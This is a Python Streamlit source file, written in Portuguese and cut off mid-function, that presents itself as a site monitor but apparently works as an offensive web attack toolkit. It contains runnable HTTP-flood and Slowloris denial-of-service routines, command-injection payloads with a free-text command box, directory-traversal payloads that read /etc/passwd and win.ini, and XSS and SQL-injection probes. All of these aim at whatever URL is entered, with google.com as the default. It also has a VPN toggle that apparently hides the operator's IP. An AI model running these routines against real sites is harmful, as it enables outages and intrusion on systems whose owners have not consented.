import json
import os
import time
from datetime import datetime
import pandas as pd
import requests
import streamlit as st
from urllib.parse import urlparse
import socket
import ssl
import re
import threading
from bs4 import BeautifulSoup
import subprocess
import urllib3
# Desativa os avisos visuais de conexões inseguras no terminal
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Configuração base da página web
st.set_page_config(
    page_title="Monitor Web Avançado", page_icon="🛡️", layout="wide"
)

# CÓDIGO PARA DIMINUIR O CABEÇALHO (Reduz a margem do topo e encolhe o título)
st.markdown("""
    <style>
        /* 1. Reduz o espaço em branco (padding) no topo absoluto da página */
        .block-container {
            padding-top: 1.5rem !important;
            padding-bottom: 0rem !important;
        }
        
        /* 2. Diminui o tamanho da fonte do título principal H1 */
        h1 {
            font-size: 1.8rem !important;
            margin-bottom: 0.5rem !important;
        }
    </style>
""", unsafe_allow_html=True)

st.title("🛡️ Sistema de Monitorização com Alertas Críticos")

# <<< COLOQUE O MONITOR AQUI: LOGO ABAIXO DO TÍTULO >>>
monitor_execucao_placeholder = st.empty()

# 1. INICIALIZAÇÃO DO ESTADO DA SESSÃO
if "executando" not in st.session_state:
    st.session_state.executando = False
if "ultimo_url" not in st.session_state:
    st.session_state.ultimo_url = ""
if "primeira_execucao" not in st.session_state:
    st.session_state.primeira_execucao = True

FICHEIRO_DADOS = "historico_analise.json"

def simular_http_flood(url, total_requisicoes=100):
    base_url = url.rstrip('/')
    cabecalhos = {"User-Agent": "Mozilla/5.0 (Bot de Teste de Stress)"}
    
    sucessos = 0
    falhas = 0
    tempos_resposta = [] # Lista para guardar os ms de cada requisição [1]
    
    # Objeto de bloqueio para garantir que as threads guardam os tempos na lista sem conflito
    lock = threading.Lock()

    def enviar_requisicao():
        nonlocal sucessos, falhas
        try:
            inicio_req = time.time()
            res = requests.get(base_url, headers=cabecalhos, timeout=3, verify=False)
            fim_req = time.time()
            
            tempo_ms = int((fim_req - inicio_req) * 1000)
            
            with lock:
                tempos_resposta.append(tempo_ms)
                if res.status_code == 200:
                    sucessos += 1
                else:
                    falhas += 1
        except:
            with lock:
                falhas += 1

    # Disparar os fios de execução em simultâneo
    threads = []
    for _ in range(total_requisicoes):
        t = threading.Thread(target=enviar_requisicao)
        threads.append(t)
        t.start()

    for t in threads:
        t.join()

    # Cálculos estatísticos dos tempos obtidos
    if tempos_resposta:
        media_ms = int(sum(tempos_resposta) / len(tempos_resposta))
        melhor_ms = min(tempos_resposta)
        pior_ms = max(tempos_resposta)
    else:
        media_ms, melhor_ms, pior_ms = 0, 0, 0

    taxa_queda = int((falhas / total_requisicoes) * 100) if total_requisicoes > 0 else 0

    return {
        "total": total_requisicoes,
        "sucessos": sucessos,
        "falhas": falhas,
        "taxa_queda": taxa_queda,
        "media_ms": media_ms,
        "melhor_ms": melhor_ms,
        "pior_ms": pior_ms
    }

def simular_slowloris_leve(url, conexoes_alvo=20):
    hostname = urlparse(url).netloc
    if not hostname:
        hostname = (
            urlparse("http://" + url).netloc
            or url.replace("http://", "").split("/")[0]
        )

    # Limpar portas se existirem para o socket conectar puro
    if ":" in hostname:
        host_puro = hostname.split(":")[0]
        porta_pura = int(hostname.split(":")[1])
    else:
        host_puro = hostname
        porta_pura = 80  # Padrão HTTP local

    sockets_abertos = []
    falhas_conexao = 0

    # Tenta abrir múltiplas conexões paradas
    for _ in range(conexoes_alvo):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(2.0)
            s.connect((host_puro, porta_pura))
            # Envia um cabeçalho incompleto para manter a linha ocupada
            s.send(
                f"GET /?{time.time()} HTTP/1.1\r\nUser-Agent: SlowlorisBot\r\n".encode(
                    "utf-8"
                )
            )
            sockets_abertos.append(s)
        except:
            falhas_conexao += 1

    # Fecha imediatamente os sockets para não derrubar o seu próprio ambiente de desenvolvimento de forma permanente
    for s in sockets_abertos:
        try:
            s.send("X-Keep-Alive: Max\r\n".encode("utf-8"))
            s.close()
        except:
            continue

    vulneravel = falhas_conexao > (conexoes_alvo * 0.5)
    return {
        "conexoes_tentadas": conexoes_alvo,
        "conexoes_presas": len(sockets_abertos),
        "falhas": falhas_conexao,
        "vulneravel": vulneravel,
    }

def extrair_links_da_pagina(url):
    base_url = url.rstrip('/')
    parsed_base = urlparse(url)
    
    links_detetados = []
    
    # Extensões comuns de ficheiros para monitorizar o tamanho
    extensoes_arquivos = (
        '.zip', '.pdf', '.rar', '.exe', '.mp4', '.mp3', 
        '.png', '.jpg', '.jpeg', '.gif', '.doc', '.docx', '.xls', '.xlsx'
    )
    
    try:
        cabecalhos_navegador = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"
        }
        
        resposta = requests.get(url, headers=cabecalhos_navegador, timeout=5, verify=False)
        
        if resposta.status_code == 200:
            soup = BeautifulSoup(resposta.text, 'html.parser')
            
            for tag in soup.find_all('a', href=True):
                href = tag['href'].strip()
                
                if not href or href.startswith('#') or href.startswith('javascript:'):
                    continue
                
                # Converter caminhos relativos em absolutos
                if href.startswith('/'):
                    href = f"{parsed_base.scheme}://{parsed_base.netloc}{href}"
                elif not href.startswith('http://') and not href.startswith('https://'):
                    href = f"{parsed_base.scheme}://{parsed_base.netloc}/{href}"
                
                # Evitar duplicados
                if any(item["url"] == href for item in links_detetados):
                    continue
                    
                # --- NOVO: LÓGICA DE MEDIÇÃO DE TAMANHO DE FICHEIROS ---
                tipo = "Página Web"
                tamanho_texto = "N/A"
                
                # Se o URL terminar com uma das extensões de ficheiro
                if href.lower().endswith(extensoes_arquivos):
                    tipo = "Ficheiro (" + href.split('.')[-1].upper() + ")"
                    try:
                        # Envia um pedido HEAD (lê apenas cabeçalhos, super rápido)
                        res_head = requests.head(href, headers=cabecalhos_navegador, timeout=2, verify=False, allow_redirects=True)
                        tamanho_bytes = res_head.headers.get("Content-Length")
                        
                        if tamanho_bytes:
                            # Conversão matemática: Bytes -> Kilobytes -> Megabytes
                            tamanho_mb = float(tamanho_bytes) / (1024 * 1024)
                            # Se for menor que 0.1 MB, exibe em KB para melhor leitura
                            if tamanho_mb < 0.1:
                                tamanho_kb = float(tamanho_bytes) / 1024
                                tamanho_texto = f"{tamanho_kb:.2f} KB"
                            else:
                                tamanho_texto = f"{tamanho_mb:.2f} MB"
                        else:
                            tamanho_texto = "Tamanho Oculto pelo Servidor"
                    except:
                        tamanho_texto = "Erro ao medir"
                
                links_detetados.append({
                    "url": href,
                    "tipo": tipo,
                    "tamanho": tamanho_texto
                })
                    
    except Exception as e:
        return {"sucesso": False, "dados": [f"🚨 Falha ao analisar: {str(e)}"]}
        
    return {
        "sucesso": True, 
        "dados": links_detetados if links_detetados else ["ℹ️ Nenhuma hiperligação visível encontrada."]
    }

def auditoria_dns_avancada(url):
    hostname = urlparse(url).netloc or url.replace("https://", "").replace("http://", "").split("/")[0]
    alertas = []
    
    # 1. Falta de Proteção Anti-Spoofing (SPF/DMARC) via nslookup em Python
    try:
        # Procurar registos TXT no DNS para extrair assinaturas SPF/DMARC
        import subprocess
        # Executa nslookup nativo do sistema operacional de forma segura
        resultado_txt = subprocess.check_output(["nslookup", "-type=TXT", hostname], stderr=subprocess.STDOUT, text=True, timeout=4)
        conteudo_dns = resultado_txt.lower()
        
        if "v=spf1" not in conteudo_dns:
            alertas.append("❌ Falta de Proteção SPF: Qualquer pessoa pode disparar e-mails falsos em nome do seu domínio.")
        if "v=dmarc1" not in conteudo_dns:
            alertas.append("❌ Falta de Proteção DMARC: Servidores externos não sabem como mitigar spoofing vindo deste domínio.")
    except:
        alertas.append("⚠️ Não foi possível validar os registos SPF/DMARC via DNS público.")

    # 2. Simulação de Transferência de Zona DNS (AXFR)
    # Tenta estabelecer conexão com a porta de transferência de zona (53 TCP) para validar barreira
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            s.settimeout(1.0)
            if s.connect_ex((hostname, 53)) == 0:
                alertas.append("⚠️ Porta DNS 53 (TCP) Aberta: O servidor pode permitir transferência de zona (AXFR) se mal configurado.")
    except:
        pass

    # 3. Análise de Risco de Subdomain Takeover (Verificação de CNAMEs órfãos)
    try:
        resultado_cname = subprocess.check_output(["nslookup", "-type=CNAME", hostname], stderr=subprocess.STDOUT, text=True, timeout=4)
        cname_content = resultado_cname.lower()
        provedores_risco = ["github.io", "s3.amazonaws", "myshopify", "heroku", "azurewebsites"]
        for provedor in provedores_risco:
            if provedor in cname_content:
                alertas.append(f"⚠️ Apontamento CNAME para Provedor Cloud ({provedor}): Risco potencial de Subdomain Takeover se a conta expirar.")
    except:
        pass

    return alertas if alertas else ["✅ Configurações de DNS seguras e bem estruturadas!"]


def auditoria_infraestrutura_fuga(url):
    base_url = url.rstrip('/')
    alertas = []
    
    # 1. Diretórios de Desenvolvimento, Configuração e Backups
    arquivos_fuga = {
        "/robots.txt": "robots.txt (Pode revelar caminhos sensíveis do sistema se mal mapeado)",
        "/composer.json": "composer.json exposto (Revela dependências e bibliotecas backend internas)",
        "/package.json": "package.json exposto (Fuga de informação sobre frameworks frontend e scripts)",
        "/backup.zip": "Ficheiro de Backup Compactado (.zip) detetado na raiz do servidor!",
        "/.git/config": "Diretório .git exposto! Risco crítico de download completo do código fonte."
    }
    
    cabecalhos = {"User-Agent": "Mozilla/5.0"}
    for caminho, descricao in arquivos_fuga.items():
        try:
            res = requests.head(base_url + caminho, headers=cabecalhos, timeout=3, allow_redirects=False)
            if res.status_code == 200:
                alertas.append(f"🛑 Fuga de Informação: Ficheiro `{descricao}` acessível publicamente.")
        except:
            continue

    # 2. Exposição de Servidores de Base de Dados (Validação com base nas portas já recolhidas)
    # Cruza os cabeçalhos de resposta para tentar capturar Banner Grabbing
    try:
        res_banner = requests.get(base_url, headers=cabecalhos, timeout=3)
        servidor_banner = res_banner.headers.get("Server", "")
        tecnologia_banner = res_banner.headers.get("X-Powered-By", "")
        
        if servidor_banner:
            alertas.append(f"ℹ️ Banner Grabbing (Servidor): Detetado `{servidor_banner}`. Mantenha atualizado contra CVEs.")
        if tecnologia_banner:
            alertas.append(f"ℹ️ Banner Grabbing (Linguagem): Detetada tecnologia `{tecnologia_banner}`.")
    except:
        pass

    return alertas if alertas else ["✅ Nenhuma fuga de informação básica ou diretório crítico exposto."]


def auditoria_reputacao_listas(url):
    hostname = urlparse(url).netloc or url
    alertas = []
    
    # Consultar um serviço de verificação de DNS Blacklist (DNSBL) comum para Spam/Malware
    bl_servidores = ["zen.spamhaus.org", "bl.spamcop.net"]
    try:
        ip_alvo = socket.gethostbyname(hostname)
        # Inverter o IP para consultar a DNSBL (ex: 1.2.3.4 vira 4.3.2.1.zen.spamhaus.org)
        ip_invertido = ".".join(reversed(ip_alvo.split(".")))
        
        for bl in bl_servidores:
            try:
                socket.gethostbyname(f"{ip_invertido}.{bl}")
                alertas.append(f"🛑 REPUTAÇÃO CRÍTICA: O IP do domínio está listado na Blacklist `{bl}` por Malware/Spam!")
            except socket.gaierror:
                continue # Se der erro de nome não encontrado, significa que está LIMPO na lista negra
    except:
        pass
        
    return alertas if alertas else ["✅ Domínio limpo. Sem registos ativos em listas negras de reputação."]

def extrair_dados_ssl(url):
    try:
        # Extração robusta do domínio limpo
        parsed_url = urlparse(url)
        hostname = parsed_url.netloc
        if not hostname:
            hostname = urlparse("https://" + url).netloc or url.split('/')[0]

        # Testar primeiro se a porta 443 (HTTPS) está aberta antes de ler o certificado
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            s.settimeout(1.5)
            if s.connect_ex((hostname, 443)) != 0:
                return {
                    "valido": False,
                    "emissor": "Nenhum (HTTP simples)",
                    "expira_em": "N/A",
                    "dias_restantes": 0,
                    "erro": "Porta 443 fechada. O site usa HTTP simples."
                }

        # Se a porta estiver aberta, lê o certificado normalmente
        context = ssl.create_default_context()
        with socket.create_connection((hostname, 443), timeout=3) as sock:
            with context.wrap_socket(sock, server_hostname=hostname) as ssock:
                cert = ssock.getpeercert()
                formato_data_ssl = r'%b %d %H:%M:%S %Y %Z'
                data_expiracao = datetime.strptime(cert['notAfter'], formato_data_ssl)
                dias_restantes = (data_expiracao - datetime.now()).days

                emissor = "Desconhecido"
                for item in cert.get('issuer', []):
                    for sub_item in item:
                        if sub_item == 'organizationName':
                            emissor = sub_item
                            break
                        
                return {
                    "valido": True, "emissor": emissor, "expira_em": data_expiracao.strftime("%Y-%m-%d"),
                    "dias_restantes": dias_restantes, "erro": None
                }
    except Exception as e:
        return {
            "valido": False, "emissor": "Nenhum", "expira_em": "N/A", "dias_restantes": 0, "erro": str(e)
        }

# 2. FUNÇÃO PARA LIMPAR O HISTÓRICO JSON
def limpar_historico():
    if os.path.exists(FICHEIRO_DADOS):
        os.remove(FICHEIRO_DADOS)
    st.session_state.executando = False

def ligar_vpn_sistema_linux(nome_conexao):
    if not nome_conexao:
        return {"sucesso": False, "erro": "Por favor, introduza o nome da ligação VPN."}
    try:
        # Comando nativo do Linux para ativar uma conexão de rede existente
        resultado = subprocess.run(
            ["nmcli", "connection", "up", nome_conexao], 
            stdout=subprocess.PIPE, 
            stderr=subprocess.PIPE, 
            text=True, 
            timeout=10
        )
        if resultado.returncode == 0:
            time.sleep(4.0) # Aguarda a atribuição do novo endereço IP pela rede
            return {"sucesso": True, "erro": None}
        else:
            return {"sucesso": False, "erro": resultado.stderr.strip()}
    except Exception as e:
        return {"sucesso": False, "erro": str(e)}

def desligar_vpn_sistema_linux(nome_conexao):
    if not nome_conexao:
        return False
    try:
        # Comando nativo do Linux para desativar a conexão
        subprocess.run(["nmcli", "connection", "down", nome_conexao], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=5)
        time.sleep(2.0)
        return True
    except:
        return False

def verificar_estado_vpn_linux(nome_conexao):
    if not nome_conexao:
        return False
    try:
        # Pergunta ao NetworkManager se a conexão específica está ativa (STATE = activated)
        resultado = subprocess.run(["nmcli", "-t", "-f", "NAME,STATE", "connection", "show", "--active"], stdout=subprocess.PIPE, text=True)
        return nome_conexao in resultado.stdout
    except:
        return False

# 3. CONFIGURAÇÕES NA BARRA LATERAL
st.sidebar.header("⚙️ Configurações")
url_input = st.sidebar.text_input("URL do site:", "https://google.com/")

# NOVA CHECKBOX: Permite ao utilizador ligar/desligar os redirecionamentos
seguir_redirecionamentos = st.sidebar.checkbox(
    "Seguir Redirecionamentos", 
    value=True, 
    help="Se desativar, o monitor testa apenas o primeiro contacto direto, diminuindo, por exemplo o tempo de resposta do Google para ~50ms."
)

# NOVA CHECKBOX: Se estiver desativada, reduz a segurança e aceita HTTP/Certificados inválidos
validar_ssl_estrito = st.sidebar.checkbox(
    "Validar SSL", 
    value=True,
    help="Se desativar, a aplicação ignora barreiras de certificados e permite testar sites em HTTP simples sem dar erro de conexão."
)

intervalo = st.sidebar.number_input(
    "Intervalo de teste (segundos):", min_value=1, value=5, step=1
)

# Mecanismo automático: Se o URL mudar, limpa o histórico para reiniciar o gráfico
if url_input != st.session_state.ultimo_url:
    limpar_historico()
    st.session_state.primeira_execucao = True  # Força verificação completa no novo URL
    st.session_state.ultimo_url = url_input

# Botões de Controlo
col_btn1, col_btn2 = st.sidebar.columns(2)
with col_btn1:
    if st.button("▶️ Iniciar", use_container_width=True):
        st.session_state.executando = True
with col_btn2:
    if st.button("⏹️ Parar", use_container_width=True):
        st.session_state.executando = False
        st.session_state.primeira_execucao = True  # Reseta para a próxima vez que iniciar

# Botão manual para Limpar Histórico na Barra Lateral
st.sidebar.divider()
if st.sidebar.button("🗑️ Reiniciar Gráfico / Limpar JSON", type="primary"):
    limpar_historico()
    st.sidebar.success("Histórico apagado com sucesso!")
    st.rerun()

# Estado Visual do Monitor
if st.session_state.executando:
    st.sidebar.markdown("🟢 **Estado:** Ativo")
else:
    st.sidebar.markdown("🔴 **Estado:** Parado")

# ==========================================
# 4. CONFIGURAÇÃO VISUAL DA SIDEBAR (MÓDULO VPN)
# ==========================================
st.sidebar.divider()
st.sidebar.subheader("🌐 VPN Nativa do Sistema Linux")

# Caixa para introduzir o nome da VPN que viu no comando 'nmcli connection show'
nome_vpn_input = st.sidebar.text_input("Nome da sua VPN no Linux:", value="vpnbook-fr200-tcp443")

# Verifica reativamente se a VPN do sistema está ligada ou desligada neste momento
vpn_ativa = verificar_estado_vpn_linux(nome_vpn_input)

# Cria as colunas explicitamente DENTRO da barra lateral para o alinhamento ficar perfeito
col_vpn1, col_vpn2 = st.sidebar.columns(2)

with col_vpn1:
    # CORREÇÃO: Usar st.button puro aqui dentro, pois o bloco 'with' já sabe que está na sidebar
    if st.button("🔌 Ligar", use_container_width=True, disabled=vpn_ativa):
        st.info("A ativar a VPN...")
        res_vpn = ligar_vpn_sistema_linux(nome_vpn_input)
        if res_vpn["sucesso"]:
            st.success("VPN Ativada!")
            st.rerun()
        else:
            st.error(f"Erro: {res_vpn['erro']}")

with col_vpn2:
    # CORREÇÃO: Usar st.button puro aqui dentro
    if st.button("❌ Desligar", use_container_width=True, disabled=not vpn_ativa):
        desligar_vpn_sistema_linux(nome_vpn_input)
        st.success("VPN Desativada.")
        st.rerun()

# Indicador visual sincronizado com o Kernel do seu Linux
if vpn_ativa:
    st.sidebar.markdown("🔒 **Estado da Rede:** `Túnel VPN Ativo`")
else:
    st.sidebar.markdown("🔓 **Estado da Rede:** `IP Real Exposto`")

st.sidebar.divider()
st.sidebar.subheader("🔥 Módulo de Testes de Carga & DDoS")
volume_trafego = st.sidebar.number_input(
    "Volume de Requisições Simultâneas:", min_value=10, max_value=5000, value=50, step=10
)
btn_flood = st.sidebar.button("🌊 Disparar Teste de carga", use_container_width=True)
btn_slowloris = st.sidebar.button("⏳ Disparar DDoS", use_container_width=True)
# --- NOVO BLOCO: CAIXA E BOTÃO PARA COMMAND INJECTION ---
st.sidebar.markdown("---")
st.sidebar.markdown("**Módulo de Injeção de Comandos**")
comando_input = st.sidebar.text_input("Comando a injetar:", value="whoami", help="Exemplos para testar: whoami, id, dir, ls")
btn_cmd_injection = st.sidebar.button("💻 Disparar Command Injection", use_container_width=True)
st.sidebar.markdown("---")

# --- NOVO BLOCO: BOTÕES DE AUDITORIA AVANÇADA NA SIDEBAR ---
st.sidebar.subheader("🛡️ Auditorias Avançadas On-Demand")

# Criar os botões verticais na barra lateral
btn_xxe = st.sidebar.button("☣️ Pesquisar Falhas XML (XXE)", use_container_width=True)
btn_api_keys = st.sidebar.button("🔑 Procurar Chaves de API Expostas", use_container_width=True) # Novo
btn_cve = st.sidebar.button("🏷️ Mapear CVEs por Versão", use_container_width=True)
btn_whois = st.sidebar.button("📋 Consultar Registo WHOIS", use_container_width=True)
btn_brechas = st.sidebar.button("💥 Pesquisar Vulnerabilidades (SQLi, XSS, Ficheiros)", use_container_width=True)
btn_portas = st.sidebar.button("🚪 Pesquisar 30 Portas de Rede", use_container_width=True)
btn_dns = st.sidebar.button("🔎 Verificar Configurações de DNS", use_container_width=True)
btn_fuga = st.sidebar.button("📂 Verificar Fuga de Informação", use_container_width=True)
btn_reputacao = st.sidebar.button("☣️ Consultar Listas Negras", use_container_width=True)
btn_lfi = st.sidebar.button("📂 Pesquisar Falhas LFI (Diretórios)", use_container_width=True) 
btn_cookies = st.sidebar.button("🍪 Auditar Cookies & Banners Server", use_container_width=True) 

st.sidebar.markdown("---")
st.sidebar.subheader("📝 Módulo Especial de WordPress")
btn_wp_users = st.sidebar.button("🔎 Enumerar Utilizadores WP", use_container_width=True)
btn_wp_plugins = st.sidebar.button("🔌 Varrer Plugins Instalados", use_container_width=True)
btn_wp_files = st.sidebar.button("📁 Verificar Ficheiros Sensíveis WP", use_container_width=True)
btn_wp_login = st.sidebar.button("🔑 Auditar Rota de Login WP", use_container_width=True)
btn_wp_logs = st.sidebar.button("📄 Pesquisar Logs de Erros WP", use_container_width=True)
btn_wp_index = st.sidebar.button("📂 Testar Indexação de Pastas WP", use_container_width=True)
btn_wp_install = st.sidebar.button("⚙️ Verificar Ficheiros de Instalação WP", use_container_width=True)
btn_wp_xml = st.sidebar.button("📦 Procurar Backups XML Expostos", use_container_width=True)
btn_wp_theme = st.sidebar.button("🎨 Mapear Tema Ativo e Versão", use_container_width=True)
st.sidebar.markdown("---")
st.sidebar.subheader("🌐 Módulo Especial de Diagnóstico de Rede")
btn_net_trace = st.sidebar.button("🗺️ Mapear Rota (Traceroute)", use_container_width=True)
btn_net_dns = st.sidebar.button("⚡ Medir Latência DNS", use_container_width=True)
btn_net_zip = st.sidebar.button("🗜️ Verificar Compressão (Gzip)", use_container_width=True)
btn_net_udp = st.sidebar.button("📡 Pesquisar Portas UDP Críticas", use_container_width=True)
btn_net_v6 = st.sidebar.button("🧬 Auditar Conetividade IPv6", use_container_width=True)
btn_net_arp = st.sidebar.button("🖥️ Mapear Vizinhos de Rede (ARP)", use_container_width=True)

st.sidebar.subheader("🔎 Módulo Especial de Obtenção & Links")
btn_extrair_links = st.sidebar.button("🔗 Mapear Hiperligações da Página", use_container_width=True)
btn_fuzz_files = st.sidebar.button("📂 Força Bruta de Ficheiros Ocultos", use_container_width=True)

st.sidebar.subheader("🕵️ Módulo de Inteligência de Superfície (OSINT)")
btn_net_htaccess = st.sidebar.button("⚙️ Analisar Ficheiros de Diretivas (.htaccess)", use_container_width=True)
btn_net_social = st.sidebar.button("📧 Rastrear E-mails e Contactos", use_container_width=True)
btn_net_owasp = st.sidebar.button("🧩 Validar Cabeçalhos OWASP adicionais", use_container_width=True)
btn_net_swagger = st.sidebar.button("📜 Procurar Documentação de APIs", use_container_width=True)

st.sidebar.subheader("🔒 Módulo de Auditoria Criptográfica & Brute Force")
btn_net_ratelimit = st.sidebar.button("💥 Testar Rate Limiting (Força Bruta)", use_container_width=True)
btn_net_logs = st.sidebar.button("📄 Procurar Ficheiros de Log Expostos", use_container_width=True)
btn_net_tls = st.sidebar.button("📜 Validar Cifras TLS Obsoletas", use_container_width=True)
btn_net_sectxt = st.sidebar.button("🛡️ Verificar Conformidade security.txt", use_container_width=True)

st.sidebar.subheader("🏗️ Módulo de Arquitetura de Software & CORS")
btn_net_docker = st.sidebar.button("📦 Pesquisar Ficheiros de Configuração Docker", use_container_width=True)
btn_net_cors = st.sidebar.button("🧬 Auditar Políticas de CORS", use_container_width=True)
btn_net_ide = st.sidebar.button("💻 Procurar Resíduos de IDE / Dumps SQL", use_container_width=True)
btn_net_mail = st.sidebar.button("📧 Verificar Configurações de Mailer PHP", use_container_width=True)

# Reservas de espaço dinâmico na interface
alerta_som_placeholder = st.empty()
# NOVO: Espaço fixo na página central para renderizar o resultado das auditorias on-demand
painel_auditoria_on_demand = st.empty()
conteudo_dinamico = st.empty()

def testar_command_injection(url, comando_usuario):
    base_url = url.rstrip('/')
    alertas = []
    
    # Se o utilizador não escrever nada, define um padrão inofensivo
    if not comando_usuario:
        comando_usuario = "whoami"
        
    # Delimitadores de terminal para injetar o comando (junta o comando ao fluxo do servidor)
    payloads = [
        f"; {comando_usuario}",
        f"&& {comando_usuario}",
        f"| {comando_usuario}"
    ]
    
    # Parâmetros que comummente executam comandos de sistema por trás do código
    parametros_alvo = ["?ip=", "?host=", "?cmd=", "?query=", "?run="]
    
    # Assinaturas conhecidas de respostas do sistema (para validar se o comando funcionou)
    assinaturas_sistema = [
        "root", "www-data", "nt authority", "system32", "uid=", "gid=",
        "arquivos", "diretório", "volume", "index.php"
    ]
    
    cabecalhos_navegador = {"User-Agent": "Mozilla/5.0"}
    vulneravel = False
    
    for param in parametros_alvo:
        for payload in payloads:
            try:
                # Constrói o URL malicioso (ex: http://localhost/?ip=127.0.0.1 && whoami)
                url_teste = f"{base_url}{param}127.0.0.1{payload}"
                resposta = requests.get(url_teste, headers=cabecalhos_navegador, timeout=4, verify=False)
                conteudo = resposta.text.lower()
                
                # Se o comando for executado e o output do comando (ou assinaturas do sistema)
                # aparecer dentro do código HTML do site, a brecha é confirmada
                if any(assinatura in conteudo for i, assinatura in enumerate(assinaturas_sistema)) or comando_usuario.lower() in conteudo:
                    alertas.append(f"🔥 Risco Crítico: Suscetível a Injeção de Comandos (Command Injection) no parâmetro `{param}`!")
                    alertas.append(f"ℹ️ Comando injetado com sucesso: `{comando_usuario}`")
                    vulneravel = True
                    break
            except:
                continue
        if vulneravel:
            break
            
    return alertas if alertas else [f"✅ Nenhuma evidência de execução do comando `{comando_usuario}` nos parâmetros comuns do sistema."]

def auditar_seguranca_cookies_e_banners(url):
    alertas = []
    try:
        cabecalhos_navegador = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"}
        resposta = requests.get(url, headers=cabecalhos_navegador, timeout=5, verify=False)
        
        # --- 1. AUDITORIA DE COOKIES ---
        if resposta.cookies:
            for cookie in resposta.cookies:
                # Verificar se falta HttpOnly
                if not cookie.has_nonstandard_attr('HttpOnly') and 'httponly' not in [k.lower() for k in cookie._rest.keys()]:
                    alertas.append(f"⚠️ Cookie Inseguro: `{cookie.name}` não usa HttpOnly (Risco de roubo via XSS).")
                # Verificar se falta Secure
                if not cookie.secure:
                    alertas.append(f"⚠️ Cookie Inseguro: `{cookie.name}` não usa flag Secure (Viaja em texto limpo via HTTP).")
        else:
            alertas.append("ℹ️ Informação: O site não gerou cookies de sessão nesta página.")

        # --- 2. BANNER GRABBING ESTENDIDO ---
        server_header = resposta.headers.get("Server", "")
        powered_header = resposta.headers.get("X-Powered-By", "")
        
        if server_header:
            alertas.append(f"🛑 Fuga de Informação: Cabeçalho 'Server' expõe a infraestrutura: `{server_header}`.")
        if powered_header:
            alertas.append(f"🛑 Fuga de Informação: Cabeçalho 'X-Powered-By' expõe a linguagem: `{powered_header}`.")
            
    except Exception as e:
        return [f"🚨 Falha ao analisar cabeçalhos/cookies: {str(e)}"]
        
    return alertas if alertas else ["✅ Cookies de sessão e cabeçalhos de servidor devidamente protegidos!"]


def testar_local_file_inclusion(url):
    base_url = url.rstrip('/')
    alertas = []
    
    # Parâmetros comuns que costumam carregar páginas dinamicamente
    parametros_alvo = ["?page=", "?file=", "?path=", "?include="]
    
    # Payloads universais para forçar a leitura do sistema operativo (Linux e Windows)
    payloads_lfi = [
        "../../../../../../../../etc/passwd",      # Assinatura Linux
        "../../../../../../../../windows/win.ini"    # Assinatura Windows
    ]
    
    cabecalhos_navegador = {"User-Agent": "Mozilla/5.0"}
    vulneravel = False
    
    for param in parametros_alvo:
        for payload in payloads_lfi:
            try:
                # Constrói o URL malicioso (ex: http://localhost/?page=../../../../etc/passwd)
                url_teste = f"{base_url}{param}{payload}"
                resposta = requests.get(url_teste, headers=cabecalhos_navegador, timeout=4, verify=False)
                conteudo = resposta.text.lower()
                
                # Procura por assinaturas de ficheiros internos do sistema dentro do HTML retornado
                if "root:x:0:0:" in conteudo or "[extensions]" in conteudo or "for 16-bit app support" in conteudo:
                    alertas.append(f"🔥 BRECHA CRÍTICA: Suscetível a Local File Inclusion (LFI) através do parâmetro `{param}`!")
                    vulneravel = True
                    break
            except:
                continue
        if vulneravel:
            break
            
    return alertas if alertas else ["✅ Nenhuma falha de retrocesso de diretório (LFI) detetada nos parâmetros comuns."]

def simular_teste_vulnerabilidades(url):
    # Extrair o domínio base de forma limpa
    base_url = url.rstrip('/')
    
    brechas_detetadas = []
    paginas_expostas = []
    
    # 1. Teste de Diretórios Sensíveis expostos (Ficheiros de Configuração e Painéis)
    diretorios_criticos = [
        "/admin", "/login", "/.env", "/.git/HEAD", "/config.php", 
        "/wp-admin", "/backup.sql", "/server-status"
    ]
    
    for caminho in diretorios_criticos:
        try:
            # Enviar pedido leve (HEAD) apenas para ver se o ficheiro existe (Código 200)
            status_caminho = requests.head(base_url + caminho, timeout=3, allow_redirects=False).status_code
            if status_caminho == 200:
                paginas_expostas.append(caminho)
        except:
            continue

    # CORREÇÃO: Pausa furtiva entre tentativas de acesso a ficheiros proibidos
    time.sleep(0.4)     

    if paginas_expostas:
        brechas_detetadas.append(f"Diretórios expostos publicamente: {', '.join(paginas_expostas)}")

    # 2. Teste de Vulnerabilidade de Cross-Site Scripting (XSS) Reflexivo básico
    # Envia um payload JavaScript inofensivo para ver se o servidor o devolve sem filtrar
    payload_xss = "?q=<script>alert(1)</script>"
    try:
        resposta_xss = requests.get(base_url + payload_xss, timeout=3)
        if "<script>alert(1)</script>" in resposta_xss.text:
            brechas_detetadas.append("Vulnerabilidade Potencial: Suscetível a ataques de Injeção XSS!")
    except:
        pass

   # --- 3. TESTE DE INJEÇÃO SQL (SQLi) ---
    # Envia payloads clássicos que quebram queries SQL mal protegidas
    payloads_sqli = ["' OR '1'='1", "1' OR 1=1 --", "' UNION SELECT NULL --"]
    
    # Assinaturas comuns de erros de base de dados para detetar a brecha
    erros_sql = [
        "you have an error in your sql syntax",
        "unclosed quotation mark after the character string",
        "oracle error",
        "postgresql query failed",
        "driver exception",
        "sqlite3.OperationalError"
    ]
    
    sqli_vulneravel = False
    for payload in payloads_sqli:
        try:
            # Testa injetando o payload num parâmetro genérico '?id='
            resposta_sqli = requests.get(f"{base_url}?id={payload}", timeout=3)
            conteudo_resposta = resposta_sqli.text.lower()
            
            # Se o site devolver um erro de sintaxe SQL, a brecha existe
            if any(erro in conteudo_resposta for erro in erros_sql):
                sqli_vulneravel = True
                break
        except:
            continue
            
    if sqli_vulneravel:
        brechas_detetadas.append("Brecha Grave: Vulnerável a Injeção de SQL (SQLi) no URL!")


    return {
        "vulneravel": len(brechas_detetadas) > 0,
        "total_brechas": len(brechas_detetadas),
        "lista_brechas": brechas_detetadas if brechas_detetadas else ["Nenhuma brecha crítica exposta detetada."]
    }

def verificar_portas_abertas(url):
    # Extrair apenas o domínio ou IP limpo
    hostname = urlparse(url).netloc
    if not hostname:
        hostname = urlparse("https://" + url).netloc
        
    # Lista expandida com as 30 portas mais importantes em auditorias de segurança
